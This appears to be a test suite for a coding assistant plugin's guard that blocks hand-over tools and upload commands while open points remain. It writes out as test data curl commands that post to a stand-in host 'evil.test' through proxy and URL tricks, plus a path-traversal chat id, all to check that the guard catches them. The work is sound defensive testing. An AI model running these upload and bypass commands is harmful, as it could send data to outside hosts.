// The working hooks, run through the guard engine: the reminder on every message (stage prompt) and the
// done gate on open points (stage delivery; plugin/scripts/prompt_reminder.py, delivery_gate.py,
// checks/). Each rule has a planted case it must catch and one it must let through (practice 0003).
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { writeFileSync, mkdirSync, existsSync, rmSync, readFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { join } from 'node:path';
import { SCRIPTS, chatFile, diskProfile, makeWorld, plan, run, seed } from './guard-helpers.js';

const made = [];
after(() => { for (const dir of made) rmSync(dir, { recursive: true, force: true }); });

const env = () => makeWorld(made);
const points = (e, session, text) => {
  mkdirSync(join(e.data, 'open-points'), { recursive: true });
  writeFileSync(join(e.data, 'open-points', `${session}.md`), text);
};
// A fresh data folder whose chat (s1) has one open point.
function openEnv() {
  const e = env();
  points(e, 's1', '- [ ] one open point\n');
  return e;
}
function gate(e, input, { shim = false, env: vars = {} } = {}) {
  const r = run(e, 'delivery', {}, { shell: shim, env: vars, raw: typeof input === 'string' ? input : JSON.stringify(input) });
  return { status: r.status, stderr: r.all, stdout: r.out };
}
// What Claude is told: the first message of a chat also brings a line for the user, so its answer is JSON.
const remind = (e, input, raw) => {
  const r = run(e, 'prompt', input, { raw });
  return r.out.startsWith('{') ? { ...r, out: JSON.parse(r.out).hookSpecificOutput.additionalContext } : r;
};
const answer = (e, prompt) => remind(e, { session_id: 's1', prompt });
const call = (tool, extra = {}) => ({ session_id: 's1', tool_name: tool, tool_input: {}, cwd: '/nowhere', ...extra });

test('gate: an open point blocks handing work over, and names the point', () => {
  const e = env();
  points(e, 's1', '- [x] export the icon\n- [ ] decide the star style\n');
  const r = gate(e, call('SendUserFile'));
  assert.equal(r.status, 2);
  assert.match(r.stderr, /decide the star style/);
  assert.doesNotMatch(r.stderr, /export the icon/);
});

test('gate: every delivery tool is gated, every other tool passes', () => {
  const e = openEnv();
  for (const tool of ['SendUserFile', 'mcp__claude-artifacts__publish_files', 'mcp__claude-artifacts__edit_version',
    'mcp__github__push_files', 'mcp__github__create_pull_request', 'mcp__Claude_Docs__batch']) {
    assert.equal(gate(e, call(tool)).status, 2, tool);
  }
  for (const tool of ['Bash', 'Read', 'Write', 'Edit', 'WebSearch', 'mcp__claude-artifacts__read_file', 'mcp__github__get_file_contents']) {
    assert.equal(gate(e, call(tool)).status, 0, tool);
  }
});

// Whether delivery_gate counts a Projects call as handing work over (decision 0025: not unless the project
// lists Projects under its Delivery tools, and then only a write).
const handsOver = (toolInput, tools = []) => spawnSync('python3', ['-c', 'import json,sys;import delivery_gate as g;'
  + 'print(g.delivery_reason("Projects", json.loads(sys.argv[1]), "/tmp", {"deliveryTools": json.loads(sys.argv[2])}))',
JSON.stringify(toolInput), JSON.stringify(tools)], { encoding: 'utf8', env: { ...process.env, PYTHONPATH: SCRIPTS } }).stdout.trim();

test('gate: a project may gate a shell tool by its name, as any other tool', () => {
  const reason = (tool) => spawnSync('python3', ['-c', `import delivery_gate as g; print(g.delivery_reason("${tool}", {"command": "ls"}, "/tmp", {"deliveryTools": ["PowerShell", "Monitor", "Bash"]}))`], { encoding: 'utf8', env: { ...process.env, PYTHONPATH: join(import.meta.dirname, '..', 'plugin', 'scripts') } }).stdout.trim();
  assert.deepEqual(['PowerShell', 'Monitor', 'Bash'].map(reason), ['PowerShell', 'Monitor', 'None']);
});

test('gate: a project document is a record, not a hand-over: no delivery guard stops it (decision 0025)', () => {
  const e = openEnv();
  for (const method of ['project_write', 'project_delete', 'project_read']) {
    assert.equal(gate(e, call('Projects', { tool_input: { method, path: 'x.md' } })).status, 0, method);
  }
  for (const method of ['project_write', 'project_delete', 'project_read']) {
    assert.equal(handsOver({ method, path: 'x.md' }), 'None', `${method}: no delivery guard reads it`);
  }
  assert.equal(handsOver({ method: 'project_write', path: 'x.md' }, ['Projects']), 'Projects', 'a project may list it');
  assert.equal(handsOver({ method: 'project_read', path: 'x.md' }, ['Projects']), 'None', 'and then only its writes count');
});

test('gate: the handoff document waits for open points, and is still no hand-over (decision 0044)', () => {
  const e = openEnv();
  const writes = (path, method = 'project_write', world = openEnv()) => gate(world, call('Projects', { tool_input: { method, path, content: 'x' } }));
  for (const path of ['claude/dovestar-handoff.md', 'dovestar-handoff.md', 'a/b/Dovestar-Handoff.md ']) {
    const r = writes(path);
    assert.equal(r.status, 2, path);
    assert.match(r.stderr, /done_gate: this call writes the handoff document, but 1 point/);
    assert.match(r.stderr, /once, when the work moves to another chat or stops, or after a final release, not after each step/);
    assert.match(r.stderr, /A yes covers every write of the handoff document for this plan until your next message/);
  }
  assert.equal(writes('claude/dovestar-handoff.md', ' Project_Write').status, 2, 'however the method is written');
  for (const [path, method] of [['claude/dovestar-handoff.md', 'project_read'], ['claude/dovestar-handoff.md', 'project_delete'], ['claude/notes.md'], ['claude/dovestar-handoff.md.bak'], ['dovestar-handoff.md/x'], [7], [undefined]]) {
    assert.equal(writes(path, method).status, 0, `${path} ${method}`);
  }
  assert.equal(handsOver({ method: 'project_write', path: 'claude/dovestar-handoff.md' }), 'None', 'no other delivery guard reads it');
  points(e, 's1', '- [x] done\n');
  assert.equal(writes('claude/dovestar-handoff.md', undefined, e).status, 0, 'nothing open: no question');
});

test('gate: what a yes to the handoff question covers (decision 0044)', () => {
  const writes = (e, content, path = 'claude/dovestar-handoff.md') => gate(e, call('Projects', { tool_input: { method: 'project_write', path, content } })).status;
  const sends = (e) => gate(e, call('SendUserFile', { tool_input: { files: ['/a'] } })).status;
  const e = openEnv();
  assert.equal(writes(e, 'x'), 2);
  answer(e, 'y');
  assert.equal(writes(e, 'x'), 0);
  assert.equal(writes(e, 'other text'), 0, 'every write of it');
  assert.equal(sends(e), 2, 'and nothing else');
  points(e, 's1', '- [ ] one open point\n- [ ] another\n');
  assert.equal(writes(e, 'x'), 2, 'until another point is opened');
  const f = openEnv();
  assert.equal(writes(f, 'x'), 2);
  answer(f, 'y');
  answer(f, 'go on');
  assert.equal(writes(f, 'x'), 2, 'or until the next message');
  const listed = openEnv();
  diskProfile(listed.project, '## Delivery tools\n\n- Projects\n');
  const asked = gate(listed, call('Projects', { cwd: listed.project, tool_input: { method: 'project_write', path: 'claude/dovestar-handoff.md', content: 'x' } }));
  assert.match(asked.stderr, /Projects hands work over/, 'a project that lists the tool gets the hand-over question');
  assert.doesNotMatch(asked.stderr, /A yes covers every/, 'which promises this one call only');
  const g = openEnv();
  assert.equal(sends(g), 2);
  answer(g, 'y');
  assert.equal(writes(g, 'x'), 2, 'a yes to sending a file covers no handoff');
  assert.match(readFileSync(join(import.meta.dirname, '..', 'plugin', 'skills', 'handoff', 'SKILL.md'), 'utf8'), /dovestar-handoff\.md/, 'the name the gate looks for');
});

test('gate: nothing open, or no list yet, lets delivery through', () => {
  const e = env();
  assert.equal(gate(e, call('SendUserFile')).status, 0);
  points(e, 's1', '- [x] done\n- [x] set aside by the user\n\nnotes are not points\n');
  assert.equal(gate(e, call('SendUserFile')).status, 0);
});

test('gate: each chat has its own list', () => {
  const e = env();
  points(e, 's1', '- [ ] open here\n');
  assert.equal(gate(e, call('SendUserFile', { session_id: 's2' })).status, 0);
});

test("gate: a project's profile adds its own delivery tools", () => {
  const e = env();
  points(e, 's1', '- [ ] open\n');
  diskProfile(e.project, '# Profile\n\n## Delivery tools\n- `mcp__drive__upload_file`\n\n## Caps\n- nothing\n');
  assert.equal(gate(e, call('mcp__drive__upload_file')).status, 2);
  assert.equal(gate(e, call('mcp__drive__read_file')).status, 0);
});

test('gate: unreadable input passes with a note, and the shim runs the gate', () => {
  const e = env();
  const r = gate(e, 'not json');
  assert.equal(r.status, 0);
  assert.match(r.stderr, /could not read/);
  points(e, 's1', '- [ ] open\n');
  assert.equal(gate(e, call('SendUserFile'), { shim: true }).status, 2);
});

test('gate: a request to this machine alone hands nothing over; anything that could leave it still does', () => {
  const e = env();
  points(e, 's1', '- [ ] open\n');
  const local = { http_proxy: '', HTTP_PROXY: '', https_proxy: '', HTTPS_PROXY: '', all_proxy: '', ALL_PROXY: '', no_proxy: '', NO_PROXY: '' };
  const bash = (command, vars = local) => gate(e, call('Bash', { tool_input: { command } }), { env: vars }).status;
  for (const c of ['curl -s -X POST -H "a: b" -d @f http://localhost:8787/mcp', 'curl -d x localhost:1/a', 'curl -sd x http://127.0.0.1:9', "curl -d x 'http://[::1]:3/a'", 'curl --json {} --max-time 5 http://localhost/x?y=1'])
    assert.equal(bash(c), 0, c);
  for (const c of ['curl -L -d x http://localhost', 'curl -d x http://localhost@evil.test/', 'curl -d x http://localhost.evil.test', 'curl -d x http://127.0.0.1.evil.test', 'curl -d x http://localhost http://evil.test',
    'curl -x evil.test -d x http://localhost', 'curl --proxy evil.test -d x http://localhost', 'curl --resolve localhost:80:1.2.3.4 -d x http://localhost', 'curl --connect-to ::evil.test: -d x http://localhost',
    'curl -K f -d x http://localhost', 'http_proxy=http://evil.test curl -d x http://localhost', 'export http_proxy=http://evil.test; curl -d x http://localhost', 'https_proxy=http://evil.test; curl -d x http://localhost', 'curl -d x http://$H/', 'curl -d x http://localhost$H/', 'curl -d x "http://{localhost,evil.test}/"',
    'curl --url http://evil.test -d x http://localhost', 'curl -d x', 'curl -d x http://localhost && curl -d x http://evil.test']) assert.equal(bash(c), 2, c);
  assert.equal(bash('curl -d x http://localhost', { ...local, http_proxy: 'http://proxy.test', no_proxy: '', NO_PROXY: '' }), 2, 'a proxy around the command');
  assert.equal(bash('curl -d x http://localhost', { ...local, http_proxy: 'http://proxy.test', no_proxy: 'localhost', NO_PROXY: '' }), 0);
  writeFileSync(join(e.data, '.curlrc'), 'proxy = evil.test\n');
  assert.equal(bash('curl -d x http://localhost', { ...local, CURL_HOME: e.data }), 2, "curl's own config file");
});

test("reminder: names this chat's open-points, plan and state files, lists what's open, never blocks", () => {
  const e = env();
  points(e, 's9', '- [ ] pick the icon\n- [x] done\n');
  const r = remind(e, { session_id: 's9', prompt: 'hi' });
  assert.equal(r.status, 0);
  assert.match(r.out, /• Scope: <what will be done>\n• Not: <what won't be done>\n• Stop: <where the work stops>/);
  assert.ok(r.out.includes(join(e.data, 'open-points', 's9.md')));
  assert.match(r.out, /Open now \(1\): pick the icon/);
  const lines = r.out.split('\n');
  const plan = lines.findIndex((l) => l === `Dovestar plan file: ${join(e.data, 'plans', 's9.json')}`);
  assert.ok(plan > 0, r.out);
  assert.equal(lines[plan + 1], `Dovestar state file: ${join(e.data, 'state', 's9.json')}`);
  const fresh = env();
  const bad = remind(fresh, {}, 'not json');
  assert.equal(bad.status, 0);
  assert.match(bad.out, /Scope:/);
});

test('reminder: the scope line is three lines, in order, each with a bullet', () => {
  const r = remind(env(), { session_id: 'x' });
  const at = r.out.split('\n').findIndex((l) => l.startsWith('• Scope: '));
  const three = r.out.split('\n').slice(at, at + 3);
  assert.deepEqual(three.map((l) => l.split(':')[0]), ['• Scope', '• Not', '• Stop']);
});

test('reminder: creates the open-points folder for a new chat', () => {
  const e = env();
  remind(e, { session_id: 'new' });
  assert.ok(existsSync(join(e.data, 'open-points')));
});

test('gate: a hostile or odd chat id never leaves the open-points folder, and never crashes', () => {
  const e = env();
  for (const session_id of ['../../etc/x', '..', '', 5, ['a'], null]) {
    const r = gate(e, call('SendUserFile', { session_id }));
    assert.equal(r.status, 0, JSON.stringify(session_id));
    assert.doesNotMatch(r.stderr, /Traceback/);
  }
  points(e, '.._.._etc_x', '- [ ] open\n');
  const r = gate(e, call('SendUserFile', { session_id: '../../etc/x' }));
  assert.equal(r.status, 2);
  assert.ok(r.stderr.includes(join(e.data, 'open-points')));
});

test('gate: GitHub writes of any name are gated, its reads are not', () => {
  const e = env();
  points(e, 's1', '- [ ] open\n');
  for (const tool of ['mcp__github__sub_issue_write', 'mcp__github__create_gist', 'mcp__github__fork_repository', 'mcp__x_github__push_files']) {
    assert.equal(gate(e, call(tool)).status, 2, tool);
  }
  for (const tool of ['mcp__github__get_me', 'mcp__github__list_issues', 'mcp__github__search_code', 'mcp__github__issue_read', 'mcp__github__pull_request_read']) {
    assert.equal(gate(e, call(tool)).status, 0, tool);
  }
});

test('gate: the programs of other sites hand work over as gh does, all but their reads', () => {
  const e = openEnv();
  for (const command of ['glab mr create -t x -d y', 'glab issue note 3 -m x', 'tea pr create -t x', 'twg bb prs create --title x']) assert.match(gate(e, shell(command)).stderr, /one open point/, command);
  for (const command of ['glab mr view 3', 'tea issues --state all', 'twg bb prs get 42']) assert.equal(gate(e, shell(command)).status, 0, command);
});

test('gate: every form of an open point counts, however it is spaced or left empty', () => {
  const e = env();
  for (const text of ['-  [ ] two spaces\n', '- [ ]\n', '- [ ] \n', '* [ ] star\n', '\t- [ ] tab\r\n']) {
    points(e, 's1', text);
    assert.equal(gate(e, call('SendUserFile')).status, 2, JSON.stringify(text));
  }
});

test('gate: a list that exists but cannot be read blocks a hand-over', () => {
  const e = env();
  mkdirSync(join(e.data, 'open-points', 's1.md'), { recursive: true });
  const r = gate(e, call('SendUserFile'));
  assert.equal(r.status, 2);
  assert.match(r.stderr, /can't be read/);
  assert.equal(gate(e, call('Read')).status, 0);
});

test('gate: a binary list still counts its open points, without crashing', () => {
  const e = env();
  points(e, 's1', Buffer.concat([Buffer.from([0xff, 0xfe, 0x00, 0x81]), Buffer.from('\n- [ ] still open\n')]));
  const r = gate(e, call('SendUserFile'));
  assert.equal(r.status, 2);
  assert.doesNotMatch(r.stderr, /Traceback/);
});

test('gate: odd input never crashes; a malformed project write is no hand-over either', () => {
  const e = env();
  points(e, 's1', '- [ ] open\n');
  const odd = gate(e, call(7));
  assert.equal(odd.status, 0);
  assert.doesNotMatch(odd.stderr, /Traceback/);
  assert.equal(gate(e, call('Projects', { tool_input: 'project_write x.md' })).status, 0, 'not stopped by open points');
  for (const input of ['project_write x.md', ['project_delete'], 'project_read x.md']) {
    assert.equal(handsOver(input), 'None', JSON.stringify(input));
  }
});

test("gate: a bad pattern in the profile is reported, not silently dropped", () => {
  const e = openEnv();   // with nothing open the profile isn't read at all
  diskProfile(e.project, Buffer.concat([Buffer.from('## Delivery tools\n- Foo(\n'), Buffer.from([0xff, 0x0a])]));
  const r = gate(e, call('Read'));
  assert.equal(r.status, 0);
  assert.match(r.stderr, /isn't a valid pattern/);
});

test('gate: a very long line is judged without hanging', () => {
  const e = env();
  points(e, 's1', `- [ ]${' '.repeat(200000)}\n`);
  assert.equal(gate(e, call('SendUserFile')).status, 2);
});

test('gate: a byte-order mark and every list style still show their open points', () => {
  const e = env();
  for (const text of ['\ufeff- [ ] first line after a BOM\n', '+ [ ] plus\n', '1. [ ] numbered\n', '2) [ ] numbered\n', '> - [ ] quoted\n', '-[ ] tight\n']) {
    points(e, 's1', text);
    assert.equal(gate(e, call('SendUserFile')).status, 2, JSON.stringify(text));
  }
  points(e, 's1', '1. [x] done\n> - [x] done\n');
  assert.equal(gate(e, call('SendUserFile')).status, 0);
});

test('gate: a very long chat id has its own list and blocks nothing by itself', () => {
  const e = env();
  const long = 'x'.repeat(300);
  assert.equal(gate(e, call('SendUserFile', { session_id: long })).status, 0);
  assert.equal(gate(e, call('SendUserFile', { session_id: `${long}y` })).status, 0);
});

const shell = (command) => call('Bash', { tool_input: { command } });

test('gate: shell commands that hand work over are gated, reads pass', () => {
  const e = openEnv();
  for (const command of [
    'gh pr create --fill', 'gh pr merge 12 --squash', 'gh issue comment 3 -b hi', 'gh release create v1',
    'gh gist create notes.md', 'gh repo create x --public', 'cd repo && gh pr review 4 --approve',
    'bash -c "gh pr create --fill"', 'gh api repos/o/r/issues -f title=x', 'gh api -X POST repos/o/r/forks',
    'gh api --method=PATCH repos/o/r', 'curl -X POST https://x.test', 'curl --request PUT https://x.test',
    'curl -d @body.json https://x.test', 'curl -sd "a=1" https://x.test', 'curl --data-binary @f https://x.test',
    'curl -F file=@a.zip https://x.test', 'curl -T a.zip https://x.test', 'curl --json {} https://x.test',
    'wget --post-data=a=1 https://x.test', 'wget --method=DELETE https://x.test',
    'scp dist/a.zip me@host:/srv/', 'rsync -av dist/ host:/srv/site', 'rsync -a dist/ rsync://host/mod',
    'ls && curl -X POST https://x.test | tee out',
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, command);
  }
  for (const command of [
    'gh pr view 12', 'gh pr list', 'gh issue list', 'gh api repos/o/r', 'gh release view v1',
    'curl -fsSL https://x.test', 'curl -o out.json -H "Accept: json" https://x.test', 'wget https://x.test/a.zip',
    'scp me@host:/srv/a.zip ./', 'rsync -av src/ backup/', 'npm test', 'git status', '',
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, command);
  }
});

test('gate: shell commands are split as a shell splits them', () => {
  const e = openEnv();
  for (const command of [
    'curl https://x.test \\\n  -d @body.json', 'curl -X GET https://x.test \\\n  --data-binary @f',
    'gh api repos/o/r/issues \\\n  -f title=x', "curl 'https://x.test/hook?a=1&b=2' -d @payload.json",
    "curl -H 'Content-Type: application/json; charset=utf-8' -d @x https://x.test",
    'rsync -av dist/ host:/srv/site 2>&1 | tail -5', 'scp dist/a.zip me@host:/srv/ 2>/dev/null',
    'scp dist/a.zip me@host:/srv/ > scp.log', 'curl -dfoo=bar https://x.test', 'gh api repos/o/r/issues -ftitle=x',
    'curl -XPOST https://x.test', 'GH_TOKEN=t gh pr create --fill', '/usr/bin/gh pr create', "sh -c 'curl -T a https://x.test'",
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, command);
  }
  for (const command of [
    'curl -sf https://x.test', 'curl -s -f https://x.test', 'curl -D headers.txt https://x.test',
    "curl -H 'X-Mode: PUT' https://x.test", 'gh api -X GET search/issues -f q=repo:o/r',
    "grep -rn 'gh pr create' docs/", "echo 'next: gh pr create'", 'grep -rF curl scripts/', "rg -F 'curl -X' .",
    'docker run --network none alpine', 'curl -sSfL https://x.test 2>&1 | tail -3',
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, command);
  }
  assert.match(gate(e, shell('curl -X POST https://x.test')).stderr, /curl with POST/);
});

test('gate: comments, quotes across lines, here-documents and nested shells are read as a shell reads them', () => {
  const e = openEnv();
  for (const command of [
    'echo a#b; gh pr create --fill', 'echo ${#arr[@]} && gh pr merge 1', 'echo $# && curl -d x http://h',
    'curl http://h/page#top -T file', "curl 'http://h/x'#frag -d @f",
    'echo "a\nb" && curl -d x http://h && echo "\nz"', 'git commit -m "wip\n" && gh pr create --fill && echo "\ndone"',
    "echo 'x\n' ; gh pr merge 1 ; echo '\n'", 'gh pr new', 'gh issue new', 'gh gist new f', 'gh repo new x',
    'gh pr -R o/r create', 'gh issue --repo=o/r create', "bash -lc 'gh pr create'", "bash -xc 'gh pr create'",
    "bash -c -- 'gh pr create'", 'eval "gh pr create"', 'echo "$(curl -d x http://h)"', 'echo `curl -d x http://h`',
    "sh <<< 'gh pr create'", "bash <<'EOF'\ngh pr create --fill\nEOF", 'curl -X GET -X POST http://h',
    'curl -X GET --request POST http://h', 'gh api -X GET -X POST -f a=b x', 'cd x &&\\\ngh pr create',
    'scp f [::1]:/x', 'sudo -u me curl -T a http://h', 'xargs -I {} curl -d {} http://h', 'timeout 5 gh pr create',
    'gh pr create\u0000', 'curl --dat x http://h', 'curl --upl a http://h',
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, JSON.stringify(command));
  }
  for (const command of [
    "git commit -m \"$(cat <<'EOF'\nGate curl -d and gh pr create\nEOF\n)\"",
    'git commit -m "Gate it\n\ncurl -d uploads are blocked"', "cat > notes.md <<'EOF'\nRun gh pr create when done\nEOF",
    'curl -odata.json http://h', 'curl -Ddump.txt http://h', 'curl -Hdnt:1 http://h', 'curl -sSLodist.tgz http://h',
    'curl -uadmin:secret http://h', 'echo gh pr create', 'echo curl -d x', "printf '%s\\n' curl -d",
    "bash -c 'echo gh pr create'", 'curl -G -d q=1 http://h', 'curl --get --data q=1 http://h',
    'gh pr checkout 3', 'gh pr view -R o/r 3', 'ls # see gh pr create later',
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, JSON.stringify(command));
  }
  assert.doesNotMatch(gate(e, shell('curl -u admin:secret -d x http://h')).stderr, /secret/);
});

test('gate: quotes decide what runs: text in single quotes, escapes and comments is never read', () => {
  const e = openEnv();
  for (const command of [
    "git commit -m 'Gate: block `gh pr create` and `curl -d` uploads'", 'git commit -m "Gate: block \\`gh pr create --fill\\` now"',
    '# then run `gh pr create --fill`\nls', "grep -n '`gh pr create`' README.md", "echo '$(gh pr create --fill)'",
    "node -e 'const s = `gh pr create --fill`'", "cat <<\\EOF > n.md\ngh pr create --fill\nEOF",
    'cat <<A <<B\ngh pr create\nA\ncurl -d x http://h\nB', 'python3 - <<\'EOF\'\nprint("gh pr create")\nEOF',
    'git commit -m "$(cat <<\'EOF\'\nDon\'t run gh pr create yet\nEOF\n)"',
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, JSON.stringify(command));
  }
  for (const command of [
    "# don't wait\ngh pr create --fill\n# that's it", "cd repo && bash <<'EOF'\ngh pr create --fill\nEOF",
    "sudo bash <<'EOF'\ngh pr create --fill\nEOF", 'python3 -c "print(1 << n)"\ngh pr create --fill',
    'rsync -av dist/ host:/var/www --exclude .git', 'rsync -av dist/ host:/var/www -e ssh', 'scp -P 2222 a.zip me@host:/srv/ -o x=y',
    'echo "run `gh pr create`"', 'npx gh pr create', "env -S 'gh pr create'", 'cat <<A\nx\nA\ngh pr create',
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, JSON.stringify(command));
  }
});

test('gate: every gh command but reads is gated; GraphQL only for mutations', () => {
  const e = openEnv();
  for (const command of [
    'gh workflow run deploy.yml', 'gh secret set TOKEN -b x', 'gh label create bug', 'gh pr update-branch 12',
    'gh repo archive o/r', 'gh issue lock 3', 'gh variable set A -b 1', 'gh run rerun 5', 'gh repo sync',
    "gh api graphql -f query='mutation { addStar(input: {starrableId: \"x\"}) { clientMutationId } }'",
    "gh api graphql -f 'query=  mutation{x}'", 'gh api graphql -F query=@q.graphql', 'gh api graphql --input q.json',
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, command);
  }
  for (const command of [
    'gh pr view 3', 'gh issue list --label bug', 'gh run view 12 --log', 'gh run watch 12', 'gh release download v1',
    'gh repo clone o/r', 'gh pr diff 3', 'gh pr checks 3', 'gh workflow list', 'gh secret list', 'gh variable get A',
    'gh auth status', 'gh search issues x', 'gh status', 'gh browse', 'gh --version', 'gh', 'gh pr',
    "gh api graphql -f query='query { viewer { login } }'", "gh api graphql -f query='{ viewer { login } }' --paginate",
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, command);
  }
});

test('gate: GraphQL from shell expansions, arithmetic, find -exec, parallel, process substitution, nested gh groups', () => {
  const e = openEnv();
  for (const command of [
    'gh api graphql -f query="$(cat m.graphql)"', "Q='mutation {x}'; gh api graphql -f query=\"$Q\"",
    'gh api graphql -f query="$MUTATION"', "gh api graphql -f query='# x\nmutation{x}'",
    "gh api graphql -f query='query{a} mutation{x}'", 'echo $((a<<b))\ngh pr create --fill',
    'x=$(( n << shift ))\ngh pr merge 1', 'find . -name x -exec gh gist create {} +', 'parallel gh issue close ::: 1 2',
    'diff <(curl -d x http://h) a', 'gh api -X=POST repos/o/r/forks', 'gh repo deploy-key add k.pub',
  ]) {
    assert.equal(gate(e, shell(command)).status, 2, JSON.stringify(command));
  }
  for (const command of [
    'gh repo set-default o/r', 'gh repo set-default --view', 'gh pr create --help', 'gh project item-list 1',
    'gh project field-list 1', 'gh repo deploy-key list', 'gh repo license list', 'gh repo gitignore view Node',
    'gh issue develop --list 3', "gh api -H 'X-Github-Next-Global-ID: 1' graphql -f query='{viewer{id}}'",
    "gh api --cache 1h graphql -f query='query($o:String!){viewer{id}}'", 'echo $((1<<2))', 'diff <(sort a) <(sort b)',
    'find . -name "*.md" -exec grep -l curl {} +', 'gh pr list --json number --jq ".[].number"',
  ]) {
    assert.equal(gate(e, shell(command)).status, 0, JSON.stringify(command));
  }
});

test('gate: with nothing open, a hostile command is cut off without hanging', () => {
  const e = env();
  assert.equal(gate(e, shell(`${'"$('.repeat(70000)}`)).status, 0);
});

test('gate: a "none" line in the profile adds nothing', () => {
  const e = openEnv();
  diskProfile(e.project, '## Delivery commands\n- none\n\n## Delivery tools\n- None.\n');
  assert.equal(gate(e, shell('ls none-such')).status, 0);
  assert.doesNotMatch(gate(e, call('None')).stderr, /None hands work over/, 'only a tool nobody knows');
});

test('gate: shell hand-overs pass when nothing is open', () => {
  const e = env();
  points(e, 's1', '- [x] all settled\n');
  assert.equal(gate(e, shell('gh pr create --fill')).status, 0);
  assert.equal(gate(e, shell('curl -X POST https://x.test')).status, 0);
});

test('gate: the profile adds delivery commands, and a bad pattern is reported', () => {
  const e = openEnv();
  diskProfile(e.project,
    '## Delivery tools\n- none\n\n## Delivery commands\n- `\\bnetlify\\s+deploy\\b`\n- (unclosed\n\n## Caps\n');
  assert.equal(gate(e, shell('npx netlify deploy --prod')).status, 2);
  const r = gate(e, shell('npm test'));
  assert.equal(r.status, 0);
  assert.match(r.stderr, /delivery command.*Delivery commands/s);
});

test('gate: odd shell input never crashes, and a very long command doesn\'t hang', () => {
  const e = openEnv();
  for (const tool_input of [{ command: 42 }, { command: null }, 'gh pr create', ['x'], null]) {
    const r = gate(e, call('Bash', { tool_input }));
    assert.ok([0, 2].includes(r.status), JSON.stringify(tool_input));
    assert.doesNotMatch(r.stderr, /Traceback/);
  }
  assert.equal(gate(e, call('Bash', { tool_input: 'gh pr create' })).status, 2);
  assert.equal(gate(e, shell(`curl ${'-'.repeat(200000)} x`)).status, 0);
  assert.equal(gate(e, shell(`scp ${'a '.repeat(100000)}`)).status, 0);
});

test('gate: releases are hand-overs too, for everyone, while points are open', () => {
  const e = openEnv();
  for (const command of ['npm publish', 'npm -w pkg publish', 'pnpm -r publish', 'yarn npm publish', 'cargo publish',
    'npm run release', 'docker push img', 'twine upload dist/*', 'netlify deploy --prod']) {
    assert.equal(gate(e, shell(command)).status, 2, command);
  }
  for (const command of ['npm test', 'npm run build', 'docker build .', 'cargo build', 'npm pack',
    'npm publish --dry-run', 'npm pack --dry-run && npm publish --dry-run']) {
    assert.equal(gate(e, shell(command)).status, 0, command);
  }
});

// Two false alarms seen while building 0.11.0 and 0.13.0.
test('data folder: a variable whose value can\'t be worked out is no write to it; a use of the variable is', () => {
  const e = env();
  seed(e, 'plans', 's1.json', plan({ state: 'confirmed' }));   // else the gate before the yes answers first
  const tool = `python3 "${join(SCRIPTS, 'guard_state.py')}" summary --file ${chatFile(e, 'state', '.json')}`;
  const says = (command) => run(e, 'shell', { tool_name: 'Bash', tool_input: { command } }).err;
  for (const command of [`export PATH=$PATH:$HOME/.local/bin && ls; ${tool}`, `export PATH=$PATH:$HOME/.local/bin; ${tool}`, `A=$B; ${tool}`, `X=$(date); ${tool}`]) assert.doesNotMatch(says(command), /guard_data_protected/, command);
  for (const command of [`F=$B/plans; rm $F; ${tool}`, `export F=${e.data}/plans; rm -r $F`, `F=$(echo ${e.data}/state); rm -r $F`, `export X=$Y; echo hi > $X; ${tool}`]) assert.match(says(command), /guard_data_protected/, command);
});

test('change before the yes: a chat that moves to another clone of the project is no change; one there is seen', () => {
  const e = env();
  const git = (at, ...args) => spawnSync('git', ['-C', at, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...args]);
  const clone = join(e.project, '..', `${e.project.split('/').pop()}-clone`);
  made.push(clone);
  writeFileSync(join(e.project, 'a.txt'), '1');
  git(e.project, 'init', '-q');
  git(e.project, 'add', '-A');
  git(e.project, 'commit', '-qm', 'x');
  spawnSync('git', ['clone', '-q', e.project, clone]);
  writeFileSync(join(clone, 'a.txt'), 'other work');
  run(e, 'prompt', { prompt: 'please look', prompt_id: 'm1' });
  assert.equal(run(e, 'shell', { tool_name: 'Bash', tool_input: { command: 'python3 x.py' } }, { env: { CLAUDE_PROJECT_DIR: '' } }).status, 0);
  const free = { env: { CLAUDE_PROJECT_DIR: '' } };   // so the project is where the chat is
  const batch = (cwd) => run(e, 'tool-batch', { hook_event_name: 'PostToolBatch', cwd, tool_calls: [{ tool_name: 'Bash', tool_use_id: 't1', tool_input: { command: 'python3 x.py' } }] }, free);
  assert.doesNotMatch(batch(clone).err, /change_before_yes/);
  writeFileSync(join(e.project, 'a.txt'), '2');
  assert.match(batch(clone).err, /change_before_yes.*a\.txt changed/, 'in the folder the chat left');
  assert.equal(run(e, 'shell', { cwd: clone, tool_name: 'Bash', tool_input: { command: 'python3 x.py' } }, free).status, 0);
  assert.doesNotMatch(batch(clone).err, /change_before_yes/);
  writeFileSync(join(clone, 'a.txt'), '3');
  assert.match(batch(clone).err, /change_before_yes.*a\.txt changed/, 'in the folder it moved to');
});

test('no safety net fired during any of these runs', () => {
  for (const dir of made) {
    const log = join(dir, 'errors.log');
    assert.equal(existsSync(log), false, existsSync(log) ? readFileSync(log, 'utf8') : '');
  }
});

test('reminder: the shell fallback prints the same line as the python fallback', () => {
  const py = readFileSync(join(SCRIPTS, 'prompt_reminder.py'), 'utf8').match(/FALLBACK = \(([\s\S]*?)\)\n/)[1];
  const line = [...py.matchAll(/"([^"]*)"/g)].map((m) => m[1]).join('');
  const sh = readFileSync(join(SCRIPTS, 'guard.sh'), 'utf8');
  assert.ok(sh.includes(`FALLBACK="${line}"`), line);
});
